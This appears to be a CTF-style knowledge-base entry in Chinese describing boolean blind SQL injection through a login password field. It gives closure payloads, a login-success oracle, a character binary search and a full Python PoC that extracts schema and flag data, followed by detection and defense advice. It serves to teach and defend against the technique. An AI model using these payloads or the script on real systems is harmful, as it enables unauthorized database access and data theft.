---
id: web-generic-sqli-login-union-if-substr-lexicographic-blind
title: 登录密码 UNION 布尔盲注：'))) union select 1# 以登录成败为 oracle，if(SUBSTR(expr,pos,1) > 'c',1,NULL) 字符序二分提取
type: scenario
domain: web
path: web/generic/sqli
technique: login-union-if-substr-lexicographic-blind
tags:
- web
- sqli
- blind
- boolean
- union
- login
- mysql
- binary-search
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1409
  verified_at: '2026-12-20T06:16:52+08:00'
  notes: 已对照原文核对 '))) union select 1# 登录真假 oracle、响应长度 1772 判据、SUBSTR 字符序二分与跳过 35/39 码点、逐层 information_schema 提取；未复现原题服务
url: /docs/web/generic/sqli/web-generic-sqli-login-union-if-substr-lexicographic-blind/
draft: false
kb_aliases:
- 登录成功布尔盲注
- union select 1 登录 oracle
- ))) 闭合 union 盲注
- SUBSTR 字符比较二分盲注
- 登录口令字符序盲注
---

## 一句话结论

当后台登录把密码拼进 SQL、且只有“登录成功/回到登录页”两种可见结果时，可用 `'))) union select 1#` 制造登录成功、`'))) union select NULL#` 制造失败，把登录成败当作布尔 oracle；再用 `'))) union SELECT if(SUBSTR(<expr>,<pos>,1) > '<c>', 1, NULL)#` 做字符序二分（跳过会破坏语法的 `'` 与 `#`），按库名 → 表名 → 列名 → 目标值的顺序逐字符拖出数据。

## 原理

- **闭合**：登录查询形如 `... AND password = '<input>'`，且被多层括号包裹（Rails/ActiveRecord 风格 WHERE 条件常见嵌套括号）。密码填 `')))` 同时闭合字符串与右括号，`#` 注释余下部分。
- **用 UNION 造真假**：`union select 1#` 让查询返回一行、密码对应列为常量 1（非 NULL），应用据此判定登录成功；`union select NULL#` 行为空/NULL，判定失败。于是“登录成功”就是布尔真，“回到登录页”就是布尔假。
- **条件注入 + 字符序二分**：`union SELECT if(SUBSTR(expr,pos,1) > 'c', 1, NULL)#` 在条件为真时返回 1（登录成功）、假时返回 NULL（失败）。用 `>` 做字符码大小比较，在 [0,128] 上二分 7 次左右即可确定一个字符。
- **跳过危险码点**：二分中点若等于 `'`（39）或 `#`（35），字符会截断字符串或提前开始注释、破坏 payload，脚本对这两个码点先 `mid += 1` 再取字符。
- **响应判据**：成功登录页与失败登录页 HTML 长度不同（本例成功响应 `len(text) < 1772`）；脚本以此作 judge。
- **每请求刷新令牌**：登录表单是 Rails 风格，GET `/admin/sessions/new` 会下发新的 `authenticity_token`；脚本每次先 GET 页面用 BeautifulSoup 取隐藏 input 的 value 回填 POST（`authenticity_token/login_id/password/commit`），否则被 422 拦下。
- **逐层提取**：数据库名（`database()`）→ `information_schema.tables` 的 `GROUP_CONCAT(table_name)`（`where table_schema=database()`）→ `information_schema.columns` 的 `column_name`（`where table_name='flags'`）→ `select value from flags where id=1`。

## 触发条件

- 登录接口把 `password`（或用户名）拼进 SQL 字符串上下文，闭合需要 `')))` 之类（多层括号 + 单引号）。
- 页面不回显查询结果/数据库报错，但登录成功与失败状态可区分（页面长度、内容或状态码）。
- 后端支持 `UNION SELECT`、`if()`、`SUBSTR()`，且登录查询的列数/类型允许 `union select 1`（必要时按列数/类型调整常量）。
- 可自动化请求并能刷新一次性 CSRF/authenticity_token；无严格频控或账号锁定。

## 利用步骤

1. GET 登录页抓表单与 `authenticity_token`；提交 `login_id=admin` + `password='))) union select 1#` → 登录成功；`'))) union select NULL#` → 回到登录页，确认闭合、列数与 oracle。
2. 记录成功/失败响应的长度（如成功 < 1772 字符），封装 `oracle(payload)`：先 GET 登录页取新 token，再 POST；返回是否登录成功。
3. 实现 `blind(expr)`：对位置 pos 在 [0,128] 二分，payload `'))) union SELECT if(SUBSTR(expr,pos,1) > 'c', 1, NULL)#`；码点 35/39 跳过；真则 `lo=mid+1`，假则 `hi=mid-1`；`lo` 为 0 或 32（空格）时终止。
4. 依次替换 expr 提取：`database()` → 表名（`GROUP_CONCAT`）→ `flags` 的列名 → `flags` 表的 `value`（`where id=1`）。
5. 拼接输出库名、表名、列名与 flag。

## PoC

```python
import requests
from bs4 import BeautifulSoup

BASE = "http://target"
s = requests.Session()

def oracle(payload):
    html = s.get(f"{BASE}/admin/sessions/new").text
    token = BeautifulSoup(html, "lxml").find_all("input")[1]["value"]
    r = s.post(f"{BASE}/admin/sessions", data={
        "authenticity_token": token,
        "login_id": "admin",
        "password": payload,
        "commit": "Login",
    })
    return len(r.text) < 1772          # True = 登录成功 = SQL 条件为真

def blind(expr_fmt):
    out = ""
    while True:
        lo, hi = 0, 128
        while lo <= hi:
            mid = (lo + hi) // 2
            if mid in (35, 39):        # 跳过会破坏 payload 的 ' 和 #
                mid += 1
            payload = f"'))) union SELECT if({expr_fmt.format(len(out)+1)} > '{chr(mid)}', 1, NULL)#"
            if oracle(payload):
                lo = mid + 1
            else:
                hi = mid - 1
        if lo in (0, 32):              # 结束（0 或空格）
            break
        out += chr(lo)
    return out

print(blind("SUBSTR(database(),{},1)"))
print(blind("SUBSTR((SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()),{},1)"))
print(blind("SUBSTR((SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='flags'),{},1)"))
print(blind("SUBSTR((SELECT value FROM flags WHERE id=1),{},1)"))
```

## 变体与关联

- 关联：[[web-generic-sqli-boolean-blind-length-substr-intruder]]（标准布尔盲注流程）、[[web-generic-sqli-boolean-blind-parenthesis-closure-discovery]]（先确认括号闭合）、[[web-generic-sqli-login-double-write-space-comment-ascii-boolean-blind]]、[[web-generic-sqli-if-ascii-substr-sleep-time-blind-java-binary-search]]（登录点时间盲注）、[[web-generic-sqli-login-union-forge-admin-known-md5]]（登录 UNION 伪造已知哈希的管理员行）。
- 变体：`SUBSTR(...) > 'c'` 可换成 `ASCII(SUBSTR(...)) > N`；`if(cond,1,NULL)` 可放在其他可回显列；非 MySQL 改字符串函数与注释符（`--`、`/* */`）；无 UNION 时退化为报错/时间盲注。
- 边界：参数化查询、登录失败与成功响应一致、严格频控/锁定或验证码、WAF 拦 union/if/substr 时需另寻绕过。

## 检测与防御

- **根因**：密码等参数全部走参数化查询/ORM 绑定，禁止字符串拼接。
- **响应与风控**：成功/失败响应统一（长度、状态码、跳转），去掉差异；登录接口限速、失败次数锁定、验证码与异常检测。
- **检测**：审计登录请求中 `password` 出现 `union`、`if(`、`substr`、连续 `)))`、`#`、`--` 等特征；数据库账号最小权限；关闭 SQL 报错回显。一次性 CSRF 令牌只能防跨站，不能替代频率控制。
